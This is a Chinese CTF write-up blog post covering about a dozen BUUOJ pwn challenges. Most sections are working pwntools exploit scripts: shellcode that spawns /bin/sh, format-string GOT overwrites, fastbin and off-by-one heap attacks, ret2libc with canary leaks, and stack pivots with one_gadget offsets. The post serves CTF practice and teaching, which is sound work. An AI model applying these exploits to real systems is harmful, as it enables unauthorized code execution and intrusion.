---
title: "大怨种的pwn的wp"
date: 2023-07-26 12:15
source: https://www.cnblogs.com/9man/p/17581554
category: PWN
---
# 0x01 pwnable\_echo1

军训几天加暑假的活

```python
from pwn import *
context(os='linux', arch='amd64', log_level='debug')
#context(os='linux', arch='amd64')

p = process('./l3')
elf = ELF('./l3')
libc = ELF('./libc-2.23.so')
p = remote('node4.buuoj.cn', 25833)

n2b = lambda x    : str(x).encode()
rv  = lambda x    : p.recv(x)
ru  = lambda s    : p.recvuntil(s)
sd  = lambda s    : p.send(s)
sl  = lambda s    : p.sendline(s)
sn  = lambda s    : sl(n2b(n))
sa  = lambda t, s : p.sendafter(t, s)
sla = lambda t, s : p.sendlineafter(t, s)
sna = lambda t, n : sla(t, n2b(n))
ia  = lambda      : p.interactive()
rop = lambda r    : flat([p64(x) for x in r])
uu64=lambda data :u64(data.ljust(8,b'\x00'))

if args.G:
    gdb.attach(p)

shellcode = asm('''
    jmp rsp
    ''')

id = 0x6020a0
sl(shellcode)#没开NX，id写跳到栈sl(b'1')
shellcode = asm(shellcraft.sh())#直接binsh

sd(b'a'*0x28)
sl(p64(id)+shellcode)#返回到id，跳到栈，执行shellcode
ia()
```

# 0x02 \[ZJCTF 2019\]Login

![在这里插入图片描述](../images/17581554/ca495b563c2b4691b01ce6f5352d46c2.png)

![在这里插入图片描述](../images/17581554/c3733346a22c4e10819dcf6951b4f6c1.png)输入可疑账号密码报段错误。

![在这里插入图片描述](../images/17581554/46dcbffa49e449d897bd05cf3af024a4.png)  
发现调用。可以控制的话就有漏洞了。  
![在这里插入图片描述](../images/17581554/7678e15def434addb31e1bc299c19c63.png)  
汇编查看。  
![在这里插入图片描述](../images/17581554/a72465d52ce043188831da4018f49efd.png)  
继续跟进来源，是 rdi。  
![在这里插入图片描述](../images/17581554/10267ff7769c499d9b3249113a61c108.png)返回，rdi就是第一个参数，是v8，v8来自后面函数返回的参数。跟进。  
![在这里插入图片描述](../images/17581554/ef9c3236319446ca98e6f03b613421aa.png)返回的是v2。跟进v2.  
![在这里插入图片描述](../images/17581554/9182b54031354bd49d59fc88a4a7056e.png)  
在var18.  
![在这里插入图片描述](../images/17581554/177dec6ebb7f48aaac204717d3c4fdbd.png)

回到输入密码的函数，进入s。  
![在这里插入图片描述](../images/17581554/ccdaa73c43de481da9b519b2211dd26b.png)  
可以控制，控制为后门函数即可。  
![在这里插入图片描述](../images/17581554/fc196230d87b4bbdab4025f26096a26f.png)这题是浓浓的pwn逆向味道，从漏洞点一直反推，愁啊，什么时候能会啊。

## exp

```python
from pwn import *
context(os='linux', arch='amd64', log_level='debug')
#context(os='linux', arch='amd64')

p = process('./l3')
elf = ELF('./l3')
#libc = ELF('./libc-2.23.so')
#p = remote('node4.buuoj.cn', 29883)

n2b = lambda x    : str(x).encode()
rv  = lambda x    : p.recv(x)
ru  = lambda s    : p.recvuntil(s)
sd  = lambda s    : p.send(s)
sl  = lambda s    : p.sendline(s)
sn  = lambda s    : sl(n2b(n))
sa  = lambda t, s : p.sendafter(t, s)
sla = lambda t, s : p.sendlineafter(t, s)
sna = lambda t, n : sla(t, n2b(n))
ia  = lambda      : p.interactive()
rop = lambda r    : flat([p64(x) for x in r])
uu64=lambda data :u64(data.ljust(8,b'\x00'))

if args.G:
    gdb.attach(p,'b *(0x400a4a)')

sl(b'admin')
sl(b'2jctf_pa5sw0rd'+b'\x00'*(0x60-0x18-14)+p64(0x400e88))
#sl(b'2jctf_pa5sw0rd')

ia()
```

# 0x03 wustctf2020\_closed

![在这里插入图片描述](../images/17581554/6944f7ec3b6b4be3834fbb946fd5c98f.png)  
0是标准输入，1是标准输出，2是标准错误，还可以有文件。  
exec 1>&0就是将标准输出重定向到标准输入也就是没有关闭的地方。还可以exec 1>flag.txt，定向输出到文件中。  
参考https://blog.csdn.net/u011630575/article/details/52151995。  
![在这里插入图片描述](../images/17581554/9612bd2484904a5b8d716092cbf9667a.png)

# 0x04 hitcontraining\_magicheap

fastbin attack，修改fd申请内存，然后修改magic。注意要对其 7f为size。注意堆题要patch好环境。

```python
from pwn import *
context(os='linux', arch='amd64', log_level='debug')
#context(os='linux', arch='amd64')

p = process('./heap')
p = remote('node4.buuoj.cn', 26724)
elf = ELF('./heap')

n2b = lambda x    : str(x).encode()
rv  = lambda x    : p.recv(x)
ru  = lambda s    : p.recvuntil(s)
sd  = lambda s    : p.send(s)
sl  = lambda s    : p.sendline(s)
sn  = lambda s    : sl(n2b(n))
sa  = lambda t, s : p.sendafter(t, s)
sla = lambda t, s : p.sendlineafter(t, s)
sna = lambda t, n : sla(t, n2b(n))
ia  = lambda      : p.interactive()
rop = lambda r    : flat([p64(x) for x in r])

if args.G:
    gdb.attach(p)

def add(size,content):
    sla(':',b'1')
    sla(':',str(size))
    sla(':',content)

def edit(idx, content):
    sla(':',b'2')
    sla(':',str(idx))
    sla(':',str(len(content)))
    sla(':',content)

def free(idx):
    sla(':',b'3')
    sla(':',str(idx))

add(0x10,b'6')
add(0x68,b'6')
#add(0x10,b'6')
free(1) #释放到fastbin，进行fastbin attack，具体方式是修改fd为heap指针附近的地址
edit(0,b'\x00'*0x18+p64(0x71)+p64(0x6020a0-0x13))#在heap1写binsh，0x6020ad是刚才定位到的fake heap
add(0x68,b'aaaa')
add(0x68,b'aaaaaa')

#sl(b'4869')
ia()
```

![在这里插入图片描述](../images/17581554/3f6d6277c5fa44e987994a48637fcebe.png)

# 0x05 axb\_2019\_fmt32

注意调成i386。

## 1.利用 elf.got 配合 %i$s 获取got表的值

```python
w = elf.got['read']

sla(b'me:',b'a'+p32(w)+b'%8$s')#偏移自己试一下试出来
```

## 2.pwntool的格式化字符串任意地址写工具

fmtstr\_payload(8,{pr: sys},write\_size = 'byte' ,numbwritten=10)

第一个参数是参数偏移，就是%i$n的i。

第二个参数，{a:b}是指把a写成b，

第三个参数， write\_size = ‘byte’是指单位步长是byte，参数为字节（byte）、按双字节（short）还是按四字节（int），对应着hhn、hn和n，默认值是byte，即按hhn写

第四个参数，指的是已经打印了的内容，这里是10是因为0xa=1（payload前面的a）+9（repeater：的长度）。

## 3.整体思路

有点像堆，修改printf的got表为system后，运行printf(buf)时运行system('cat flag')，前面有repeater:所以加分号执行。

## 4.exp

### 借刀杀人（用system）

```python
from pwn import *
context(os='linux', arch='i386', log_level='debug')
#context(os='linux', arch='amd64')

p = process('./ax')
elf = ELF('./ax')
libc = ELF('./libc-2.23.so')
p = remote('node4.buuoj.cn', 25538)

n2b = lambda x    : str(x).encode()
rv  = lambda x    : p.recv(x)
ru  = lambda s    : p.recvuntil(s)
sd  = lambda s    : p.send(s)
sl  = lambda s    : p.sendline(s)
sn  = lambda s    : sl(n2b(n))
sa  = lambda t, s : p.sendafter(t, s)
sla = lambda t, s : p.sendlineafter(t, s)
sna = lambda t, n : sla(t, n2b(n))
ia  = lambda      : p.interactive()
rop = lambda r    : flat([p64(x) for x in r])
uu64=lambda data :u64(data.ljust(8,b'\x00'))

if args.G:
    gdb.attach(p)

w = elf.got['read']
pr = elf.got['printf']

sla(b'me:',b'a'+p32(w)+b'%8$s')


realputs = u32(p.recvuntil('\xf7')[-4:].ljust(4,b'\0'))
print("okkkkkkkkkkkkk#ykkkkkkkkkk")
print(hex(realputs))

libcbase =  realputs - libc.sym['read'] 
print(hex(realputs-libcbase))
print(hex(libcbase))

sys = libcbase + libc.sym['system']
#os = libcbase + 0x3a822

 
payload =b'a'+ fmtstr_payload(8,{pr: sys},write_size = 'byte' ,numbwritten=10)
sl(payload)
sla('\n',b';cat flag')
ia()
```

![在这里插入图片描述](../images/17581554/b3d59a49427d4684a0fe1c07c5f3eace.png)

### 单刀直入（用one shot）

```python
from pwn import *
context(os='linux', arch='i386', log_level='debug')
#context(os='linux', arch='amd64')

p = process('./ax')
elf = ELF('./ax')
libc = ELF('./libc-2.23.so')
p = remote('node4.buuoj.cn', 25538)

n2b = lambda x    : str(x).encode()
rv  = lambda x    : p.recv(x)
ru  = lambda s    : p.recvuntil(s)
sd  = lambda s    : p.send(s)
sl  = lambda s    : p.sendline(s)
sn  = lambda s    : sl(n2b(n))
sa  = lambda t, s : p.sendafter(t, s)
sla = lambda t, s : p.sendlineafter(t, s)
sna = lambda t, n : sla(t, n2b(n))
ia  = lambda      : p.interactive()
rop = lambda r    : flat([p64(x) for x in r])
uu64=lambda data :u64(data.ljust(8,b'\x00'))

if args.G:
    gdb.attach(p)

w = elf.got['read']
pr = elf.got['printf']

sla(b'me:',b'a'+p32(w)+b'%8$s')


realputs = u32(p.recvuntil('\xf7')[-4:].ljust(4,b'\0'))
print("okkkkkkkkkkkkk#ykkkkkkkkkk")
print(hex(realputs))

libcbase =  realputs - libc.sym['read'] 
print(hex(realputs-libcbase))
print(hex(libcbase))

sys = libcbase + libc.sym['system']
os = libcbase + 0x3a822

 
payload =b'a'+ fmtstr_payload(8,{pr: os},write_size = 'byte' ,numbwritten=10)
sl(payload)
#sla('\n',b';cat flag')
ia()
```

![在这里插入图片描述](../images/17581554/a07d056ae8ea4f8a97f7a863bcfb9906.png)

# 0x06 ciscn\_2019\_n\_3

这道题自己完全想出来了一个思路，参考了网上一个思路。

## 我的思路

我的思路是修改前面的打印函数地址，因为我老以为修改释放函数地址不行，实际上他是释放ptr而不是后面的内容，我以为溢出不过去。  
那么这个做法是先用打印字符串函数覆盖打印整数函数，进行两层的解引用，得到puts的got值，然后再覆盖打印函数地址为oneshot，完成提权。

```python
from pwn import *
context(os='linux', arch='i386', log_level='debug')
#context(os='linux', arch='amd64')

p = process('3')
elf = ELF('3')
libc = ELF('./libc-2.27.so')
p = remote('node4.buuoj.cn', 29921)

n2b = lambda x    : str(x).encode()
rv  = lambda x    : p.recv(x)
ru  = lambda s    : p.recvuntil(s)
sd  = lambda s    : p.send(s)
sl  = lambda s    : p.sendline(s)
sn  = lambda s    : sl(n2b(n))
sa  = lambda t, s : p.sendafter(t, s)
sla = lambda t, s : p.sendlineafter(t, s)
sna = lambda t, n : sla(t, n2b(n))
ia  = lambda      : p.interactive()
rop = lambda r    : flat([p64(x) for x in r])
uu64=lambda data :u64(data.ljust(8,b'\x00'))

if args.G:
    gdb.attach(p)

sys = elf.plt['system']
fget = elf.plt['fgets']
free = elf.plt['free']
pg = elf.got['puts']

sl(b'1')
sl(b'0')
sl(b'1')
sl(str(pg))
sl(b'1')
sl(b'1')
sl(b'1')
sl(str(pg))
#申请两个
sl(b'2')
sl(b'0')
sl(b'2')
sl(b'1')

sl(b'1')
sl(b'2')
sl(b'2')
sl(b'7')
sl(p32(0x80486de))

sl(b'3')
sl(b'0')

puts = u32(ru('\xf7')[-4:])
print(hex(puts))
base = puts - libc.sym['puts']

print('base is >>> ' ,hex(base), '\n\n\n\n\n\n\n\n\n\n')
os = base + 0x3cbea

sl(b'1')
sl(b'3')
sl(b'2')
sl(b'50')
sl(b'/bin/sh\x00')
sl(b'1')
sl(b'4')
sl(b'2')
sl(b'50')
sl(p32(sys))

sl(b'2')
sl(b'3')
sl(b'2')
sl(b'4')

sl(b'1')
sl(b'5')
sl(b'2')
sl(b'12')
sl(p32(os))


ia()

'''
0x3cbea execve("/bin/sh", esp+0x34, environ)
constraints:
  esi is the GOT address of libc
  [esp+0x34] == NULL

0x3cbec execve("/bin/sh", esp+0x38, environ)
constraints:
  esi is the GOT address of libc
  [esp+0x38] == NULL

0x3cbf0 execve("/bin/sh", esp+0x3c, environ)
constraints:
  esi is the GOT address of libc
  [esp+0x3c] == NULL

0x3cbf7 execve("/bin/sh", esp+0x40, environ)
constraints:
  esi is the GOT address of libc
  [esp+0x40] == NULL

0x6729f execl("/bin/sh", eax)
constraints:
  esi is the GOT address of libc
  eax == NULL

0x672a0 execl("/bin/sh", [esp])
constraints:
  esi is the GOT address of libc
  [esp] == NULL

0x13573e execl("/bin/sh", eax)
constraints:
  ebx is the GOT address of libc
  eax == NULL

0x13573f execl("/bin/sh", [esp])
constraints:
  ebx is the GOT address of libc
  [esp] == NULL
'''
```

![在这里插入图片描述](../images/17581554/d1cee1baada94ca9b1f49d2cd968c362.png)  
泄露基地址特写，由此我们可以为所欲为了。

![在这里插入图片描述](../images/17581554/b3f906db1a0141819a69e49b3631525c.png)

## 网上的思路

![在这里插入图片描述](../images/17581554/7c33c06e124947bbb4078c4fc4c2c956.png)

修改del函数的地址，修改成system，执行free(ptr)实际上是system(ptr)，再把ptr刚好也覆盖一下为sh就行。

```python
from pwn import *
context(os='linux', arch='i386', log_level='debug')
#context(os='linux', arch='amd64')

p = process('3')
elf = ELF('3')
libc = ELF('./libc-2.27.so')
p = remote('node4.buuoj.cn', 29921)

n2b = lambda x    : str(x).encode()
rv  = lambda x    : p.recv(x)
ru  = lambda s    : p.recvuntil(s)
sd  = lambda s    : p.send(s)
sl  = lambda s    : p.sendline(s)
sn  = lambda s    : sl(n2b(n))
sa  = lambda t, s : p.sendafter(t, s)
sla = lambda t, s : p.sendlineafter(t, s)
sna = lambda t, n : sla(t, n2b(n))
ia  = lambda      : p.interactive()
rop = lambda r    : flat([p64(x) for x in r])
uu64=lambda data :u64(data.ljust(8,b'\x00'))

if args.G:
    gdb.attach(p)

sys = elf.plt['system']
fget = elf.plt['fgets']
free = elf.plt['free']
pg = elf.got['puts']

sl(b'1')
sl(b'0')
sl(b'1')
sl(str(pg))
sl(b'1')
sl(b'1')
sl(b'1')
sl(str(pg))
#申请两个
sl(b'2')
sl(b'0')
sl(b'2')
sl(b'1')

sl(b'1')
sl(b'2')
sl(b'2')
sl(b'12')
sl(b'sh\x00\x00'+p32(sys))

sl(b'2')
sl(b'0')

ia()
```

![在这里插入图片描述](../images/17581554/f118932f6d5a4cd1948647500e5df370.png)

# 0x07 others\_babystack

开了canary，利用puts泄露canary，打ret2libc。但是要注意调试，栈有变化。（此题是独立做出，从这次开始会标注独立做出来的题目）  
![在这里插入图片描述](../images/17581554/d65ef4828c98491d9f7dc5339fded173.png)

```python
from pwn import *

context(os='linux', arch='amd64', log_level='debug')

p = process('./bs')
elf = ELF('./bs')
libc = ELF('./libc-2.23.so')


n2b = lambda x    : str(x).encode()
rv  = lambda x    : p.recv(x)
ru  = lambda s    : p.recvuntil(s)
sd  = lambda s    : p.send(s)
sl  = lambda s    : p.sendline(s)
sn  = lambda s    : sl(n2b(n))
sa  = lambda t, s : p.sendafter(t, s)
sla = lambda t, s : p.sendlineafter(t, s)
sna = lambda t, n : sla(t, n2b(n))
ia  = lambda      : p.interactive()
rop = lambda r    : flat([p64(x) for x in r])
uu64=lambda data :u64(data.ljust(8,b'\x00'))

putsplt = elf.plt['puts']
mainplt = 0x400908
putsgot = elf.got['puts']
ret = 0x040067e
rdiadd = 0x0400a93

if args.G:
    gdb.attach(p)
if args.P:
    p = remote('node4.buuoj.cn', 25456)
can = 0
sa('>>',b'1')
sl(b'aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaazaabbaabcaabdaabeaabfaabgaabhaabiaabrenlissbrenl2ssbrenl3ssaaaaaaaa')
leakc = b'aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaazaabbaabcaabdaabeaabfaabgaabhaabiaabrenlissbrenl2ssbrenl3ssaaaaaaaa'
print('-------------\n-------------\nleak payload is here >>>>  ',hex(len(leakc)),'\n-------------\n-------------')
sa('>>',b'2')

can = u64(b'\x00'+ru(b'\n')[-9:-2])
can = u64(b'\x00'+ru(b'\n')[-9:-2])
print('-------------\n-------------\ncannary is here >>>>  ',hex(can),'\n-------------\n-------------')

sla('>>',b'1')
sl(b'a'*0x88+ p64(can) + p64(rdiadd)*2 + p64(putsgot) + p64(ret) + p64(putsplt) + p64(mainplt))


sl(b'3')

rp =uu64(ru(b'\n')[:-1])
rp =uu64(ru(b'\n')[:-1])
rp =uu64(ru(b'\n')[:-1])
rp =uu64(ru(b'\n')[:-1])
rp =uu64(ru(b'\n')[:-1])
ru(b'\n>> ')
rp =u64(ru(b'\x7f').ljust(8,b'\x00'))
print('-------------\n-------------\nputsgot is here >>>>  ',hex(rp),'\n-------------\n-------------')
libcbase = rp - libc.sym['puts']
sys = libcbase + libc.sym['system']
binsh = libcbase + 0x18cd57

sla('>>',b'1')
sl(b'a'*0x88+ p64(can) + p64(rdiadd)*2 + p64(binsh) + p64(ret) + p64(sys) + p64(mainplt))
sl(b'3')
print('pwned!go ahead')

ia()
```

![在这里插入图片描述](../images/17581554/d214ebd2596d421dbdff3dd432d2f7d6.png)![在这里插入图片描述](../images/17581554/344842b727024c75b01a196731dad5d7.png)

# 0x07 pwnable\_start

独立做出。  
两段汇编代码，泄露栈地址以及ret2shellcode。

```python
from pwn import *
context(os='linux', arch='i386', log_level='debug')
#context(os='linux', arch='amd64')

p = process('./start')
elf = ELF('./start')
#libc = ELF('./libc-2.23.so')
p = remote('node4.buuoj.cn', 26356)

n2b = lambda x    : str(x).encode()
rv  = lambda x    : p.recv(x)
ru  = lambda s    : p.recvuntil(s)
sd  = lambda s    : p.send(s)
sl  = lambda s    : p.sendline(s)
sn  = lambda s    : sl(n2b(n))
sa  = lambda t, s : p.sendafter(t, s)
sla = lambda t, s : p.sendlineafter(t, s)
sna = lambda t, n : sla(t, n2b(n))
ia  = lambda      : p.interactive()
rop = lambda r    : flat([p64(x) for x in r])
uu64=lambda data :u64(data.ljust(8,b'\x00'))

if args.G:
    gdb.attach(p,'b start')

rdi = 0x00000000004006b3
readplt = 0x4004c0
mainplt = 0x8048470
write = 0x8048340
w = 0x0804A018 
sh = asm('''
    push   0x68732f
    push   0x6e69622f
    mov ebx,esp
    push 0xb
    pop eax
    xor ecx, ecx
    xor edx, edx
    int 0x80
    ''')

sd(b'a'*20+p32(0x8048087))
s = u32(ru(b'\x00')[-6:-2])
print('s is >>> ', hex(s))
print('lensh is >>> ', len(sh))
sd(b'a'*20+p32(s-4+24)+sh)

ia()
```

![在这里插入图片描述](../images/17581554/851c4af3348742d1bb4bbc6f3c6919d2.png)

# 0x08 babyfengshui\_33c3\_2016

2023.7.18  
本题目的关键在于找到绕过控制输入长度的方式，这个程序检测是否溢出是看堆加上输入长度是否到达存放name的堆，那么只需要把两个分开就可以绕过。

### 要记入堆攻击那些事儿，泄露方式还有打印堆

![在这里插入图片描述](../images/17581554/5ef63d6b203b4a09bf57a5c5e94baa1a.png)

```python
from pwn import *
context(os='linux', arch='i386', log_level='debug')

p = process('./shui')
p = remote('node4.buuoj.cn', 25443)
elf = ELF('./shui')
libc = ELF('./libc.so.6')

n2b = lambda x    : str(x).encode()
rv  = lambda x    : p.recv(x)
ru  = lambda s    : p.recvuntil(s)
sd  = lambda s    : p.send(s)
sl  = lambda s    : p.sendline(s)
sn  = lambda s    : sl(n2b(n))
sa  = lambda t, s : p.sendafter(t s)
sla = lambda t, s : p.sendlineafter(t, s)
sna = lambda t, n : sla(t, n2b(n))
ia  = lambda      : p.interactive()
rop = lambda r    : flat([p64(x) for x in r])

if args.G:
    gdb.attach(p)

def add(size,name,rsize,content):
    #p.sendlineafter(':','1')
    #p.sendlineafter(':',str(size))
    sla(':',str(0))
    sla(':',str(size))
    sla(':',(name))
    sla(':',str(rsize))
    sla(':',content)

def edit(idx, content):
    sla(':','3')
    sla(':',str(idx))
    sla(':',str(len(content)))
    sla(':',content)

def free(idx):
    sla(':','1')
    sla(':',str(idx))

def dump(idx):
    sla(':','2')
    sla(':',str(idx))

add(0x89,b'aa',0x89,b'aaaaaaaa')#0
add(0x89,b'aa',0x89,b'aaaaaaaa')#1
add(0x89,b'aa',0x89,b'aaaaaaaa')#2
add(0x89,b'aa',0x89,b'/bin/sh\x00')#3
free(0)#分割开free(2)#分开
freegot = elf.got['free']
add(0x110,b'a'*0x10,0x200,b'a'*0x100+b'8'*0x10+p32(0x118)+p32(0x91)+b'a'*0x88+p32(0)+p32(0x89)+p32(freegot)+b'freegot\x00')#4，覆盖1为freegot
dump(1)#泄露rfree = u32(ru(b'\xf7')[-4:])
print('rfree is >>>',hex(rfree))#获得基地址base = rfree - libc.sym['free']
print('base is >>>',hex(base))
os = base+0x3a819
sys = base+libc.sym['system']#覆盖free为system

edit(1,p32(sys))
free(3)#执行system('/bin/sh')
'''
0x3a80c execve("/bin/sh", esp+0x28, environ)
constraints:
  esi is the GOT address of libc
  [esp+0x28] == NULL

0x3a80e execve("/bin/sh", esp+0x2c, environ)
constraints:
  esi is the GOT address of libc
  [esp+0x2c] == NULL

0x3a812 execve("/bin/sh", esp+0x30, environ)
constraints:
  esi is the GOT address of libc
  [esp+0x30] == NULL

0x3a819 execve("/bin/sh", esp+0x34, environ)
constraints:
  esi is the GOT address of libc
  [esp+0x34] == NULL

0x5f065 execl("/bin/sh", eax)
constraints:
  esi is the GOT address of libc
  eax == NULL

0x5f066 execl("/bin/sh", [esp])
constraints:
  esi is the GOT address of libc
  [esp] == NULL
'''

ia()
```

![在这里插入图片描述](../images/17581554/aed233f0fb4a41d3b335cddf22328534.png)此题os试了是不行的。  
![在这里插入图片描述](../images/17581554/2619671712c44fb6a9b7bcdc23f4cdb8.png)

# 0x09 hws2023夏令营选拔赛 fmt

2023.7.16

### 泄漏libcbase

![在这里插入图片描述](../images/17581554/fbc98cb991d9477bb474694f16fa0194.png)

### 调整one shot

![在这里插入图片描述](../images/17581554/7b289bfb80ae45f08f3d689345842479.png)

发现rdx本来就是0，不用使用gadget的代码进行赋值，所以跳过，达到rdi rdx都是0的效果。  
使用oneshot，一发入魂。

### exp

```python
from pwn import *  
context(os='linux', arch='amd64', log_level='debug')  
#context(os='linux', arch='amd64')  
  
p = process('./fmt')  
elf = ELF('./fmt')  
libc = ELF('./libc.so.6')  
#p = remote('60.204.140.184', 30090)  
  
n2b = lambda x : str(x).encode()  
rv = lambda x : p.recv(x)  
ru = lambda s : p.recvuntil(s)  
sd = lambda s : p.send(s)  
sl = lambda s : p.sendline(s)  
sn = lambda s : sl(n2b(n))  
sa = lambda t, s : p.sendafter(t, s)  
sla = lambda t, s : p.sendlineafter(t, s)  
sna = lambda t, n : sla(t, n2b(n))  
ia = lambda : p.interactive()  
rop = lambda r : flat([p64(x) for x in r])  
uu64=lambda data :u64(data.ljust(8,b'\x00'))  
  
if args.G:  
gdb.attach(p,'b *$rebase(0x13aa)')  
  
  
sla(b'str: ',b'%8$p-%1$p-%14$p')#调试出各个参数  
  
realputs = int(ru('-')[:-1],16)#泄露got表  
piebase = int(ru('-')[:-1],16)-0x2013#泄露pie基地址（没啥用，因为开了FULLRELRO）  
ret = int(ru('\n')[:-1],16)+8#泄露返回地址  
#realputs = int(ru('\n')[:-1],16)  
  
print("okkkkkkkkkkkkk#ykkkkkkkkkk")  
print(hex(realputs))  
print(hex(piebase))  
print(hex(ret))  
x = libc.sym['_IO_file_jumps']  
print(hex(x))  
libcbase = realputs - x#计算基地址  
print(hex(realputs-libcbase))  
print(hex(libcbase))  
  
#w = elf.got['read']+piebase#没用的，因为不能改got表  
pr = elf.got['printf']+piebase  
  
#sys = libcbase + libc.sym['system']  
os = libcbase + 0xe3afe+3#跳过修改rdx，因为rdx本来就是0  
print('pr is >>> ',hex(pr))  
print('os is >>> ',hex(os))  
print('ret is >>> ',hex(ret))  
payload = fmtstr_payload(6,{ret: os},write_size='short')#因为限制长度80，所以用short方式修改  
#payload = b'%20c%6$hhn'+p64(ret)  
print('paylen is >>>',len(payload))  
sla('str: ',payload)  
ia()  
'''  
0xe3afe execve("/bin/sh", r15, r12)  
constraints:  
[r15] == NULL || r15 == NULL  
[r12] == NULL || r12 == NULL  
  
0xe3b01 execve("/bin/sh", r15, rdx)  
constraints:  
[r15] == NULL || r15 == NULL  
[rdx] == NULL || rdx == NULL  
  
0xe3b04 execve("/bin/sh", rsi, rdx)  
constraints:  
[rsi] == NULL || rsi == NULL  
[rdx] == NULL || rdx == NULL  
'''

```

# 0x0a gyctf\_2020\_borrowstack

栈迁移同时注意使用多个ret滑栈，防止返回main过程覆盖got表。使用oneshot一发入魂！

```python
from pwn import *
context(os='linux', arch='amd64', log_level='debug')
#context(os='linux', arch='amd64')

p = process('./borrow')
elf = ELF('./borrow')
libc = ELF('./libc-2.23.so')
p = remote('node4.buuoj.cn', 27585)

n2b = lambda x    : str(x).encode()
rv  = lambda x    : p.recv(x)
ru  = lambda s    : p.recvuntil(s)
sd  = lambda s    : p.send(s)
sl  = lambda s    : p.sendline(s)
sn  = lambda s    : sl(n2b(n))
sa  = lambda t, s : p.sendafter(t, s)
sla = lambda t, s : p.sendlineafter(t, s)
sna = lambda t, n : sla(t, n2b(n))
ia  = lambda      : p.interactive()
rop = lambda r    : flat([p64(x) for x in r])
uu64=lambda data :u64(data.ljust(8,b'\x00'))

if args.G:
    gdb.attach(p)

lv = 0x400699
bss = 0x601080
puts = elf.plt['puts']
putsg = elf.got['puts']
rdi =0x0000000000400703
ret = 0x4004c9

sd(b'a'*0x60+p64(bss)+p64(lv))
sd(p64(ret)*28+p64(rdi) +p64(putsg)+p64(puts)+p64(elf.sym['main']))
rputs = ru('\n')
rputs = ru('\n')
rputs = uu64(ru('\n')[:-1])


print('rputs is >>> ',hex(rputs))
base = rputs-libc.sym['puts']
print('base is >>> ',hex(base))
os = base+0x45216

sd(b'a'*0x60+p64(bss)+p64(os))
sd(b'a'*0x60+p64(bss)+p64(lv))
ia()
'''

0x45216 execve("/bin/sh", rsp+0x30, environ)
constraints:
  rax == NULL

0x4526a execve("/bin/sh", rsp+0x30, environ)
constraints:
  [rsp+0x30] == NULL

0xf02a4 execve("/bin/sh", rsp+0x50, environ)
constraints:
  [rsp+0x50] == NULL

0xf1147 execve("/bin/sh", rsp+0x70, environ)
constraints:
  [rsp+0x70] == NULL

'''
-----
```

![在这里插入图片描述](../images/17581554/c62eeced958745a2be265d9d1ba9edc1.png)

# 0x0b hitcontraining\_heapcreator

这是buu的pwn第二页最后一题，终于搞定了。  
今天自己维护了自己的库魔刀千刃（evilblade），用这个来做pwn，所以从今天开始我的exp会多一些奇怪的东西。这些大家自己理解就好了，其实大概意思就那样，理解思路最重要。

一开始不知道off-by-one（本质就是可以溢出一个字节，覆盖下一个堆块大小用来伪造堆块，从而申请新的伪造堆块的时候达到溢出的效果）

> 意思就是程序以为堆块很大（因为被改了），但实际上很小，所以可以达成溢出的效果。

但是我一开始打的是unsorted bin attack来泄露地址……有点笨了，所以前面有一些没用的代码。

> 我一定要吐槽一下这个库的问题，我之前用11.3都没问题，这次有问题。  
> 卡了我一晚上，最后换了11的库patch上才好了。

```python
from pwn import *
from evilblade import *

context(os='linux', arch='amd64')
#context(os='linux', arch='amd64', log_level='debug')

setup('./heapc')
libset('libc-2.23.so')
rsetup('node4.buuoj.cn',25102)
evgdb()

def add(size,content):
    #p.sendlineafter(':','1')
    #p.sendlineafter(':',str(size))
    sla(':',str(1))
    sla(':',str(size))
    sla(':',content)

def edit(idx, content):
    sla(':','2')
    sla(':',str(idx))
    sa(':',content)

def free(idx):
    sla(':','4')
    sla(':',str(idx))

def dump(idx):
    sla(':','3')
    sla(':',str(idx))


add(400,b'a')#0
add(0x30,b'/bin/sh\x00'*3+p64(0x21))#1
add(0x30,b'/bin/sh\x00')#2
free(0)#释放这个堆快的时候，会把自己的大小写到下一个堆块的prev_size中，实际上gdb的颜色才是堆块的可控区域
add(0x198,b'a'*7)#0
dump(0)
addr = tet('add')
addr = tet('add')
addr = get64('add')
base = getbase(addr, 'write',0x2cd7c8)

edit(0,b'/bin/sh\x00'+b'a'*0x188+p64(0x1a0)+b'\x81')#覆盖off-by-one
free(1)
free(2)

add(0x70,b'a'*0x18+p64(0x41)+p64(0)*3+p64(0x21)+p64(0x70)*3+p64(0x21)+p64(0x70)+p64(gotadd('free')))
dump(1)
addr = tet('add')
addr = u64(ru('\n')[-7:-1].ljust(8,b'\x00'))
dp('addr',hex(addr))
base = getbase(addr,'free')
symoff('free')

os = base+0xf1147
sys = symoff('system',base)

edit(1,p64(sys))

free(0)
ia()
```

![在这里插入图片描述](../images/17581554/ad770a689fc4470eaf0872a52d703ecd.png)

### 魔刀千刃的特写

诞生之日：2023.7.29

#### 魔刀千刃（evilblade）

![在这里插入图片描述](../images/17581554/d403ce404cf14580bdfa2187bd1131ca.png)  
![在这里插入图片描述](../images/17581554/682e6d6e11954e069a9bb40fe8dcef89.png)

![在这里插入图片描述](../images/17581554/4ac9b5e39b534ba6bc061f67ae321659.png)![在这里插入图片描述](../images/17581554/94e211b7374c4c47805aba2435ec6b46.png)

![在这里插入图片描述](../images/17581554/61d6b9cce6eb43ae824b3bd5b587f129.png)  
好！

# 0x0c ciscn\_2019\_s\_9

此题给了jmp esp，但是溢出空间不够，所以考虑写退回esp前0x24来执行shellcode，需要自己写一下长度不要超过32，我这儿长度21.不知道还有没有更短的？  
![在这里插入图片描述](../images/17581554/c3410ccb57ee44569294bbdbd3c530cb.png)

```python
魔刀千刃Evilblade
```

```python
from pwn import *
from evilblade import *

context(os='linux', arch='i386', log_level='debug')

setup('./s9')
#libset('libc-2.23.so')
rsetup('node4.buuoj.cn',27084)
evgdb('b *0x8048550')

shellcode = asm('''
        push 0xb
        pop eax
        push   0x68732f
        push   0x6e69622f
        mov ebx,esp
        xor ecx,ecx
        xor edx,edx
        int 0x80
        ''')


s0 = asm('''
         nop
         nop
         nop
         nop
        ''')


s1 = asm('''
         mov ebx,esp
         sub ebx,0x24
         jmp ebx
         nop
        ''')



dp('shelllen',len(shellcode))
dp('s0len',len(s0))
dp('s1len',len(s1))
sl(shellcode.ljust(32,b'a')+s0+p32(0x8048551)+s1)

ia()
```

![在这里插入图片描述](../images/17581554/02322614e78d48d7884b8838967c962b.png)

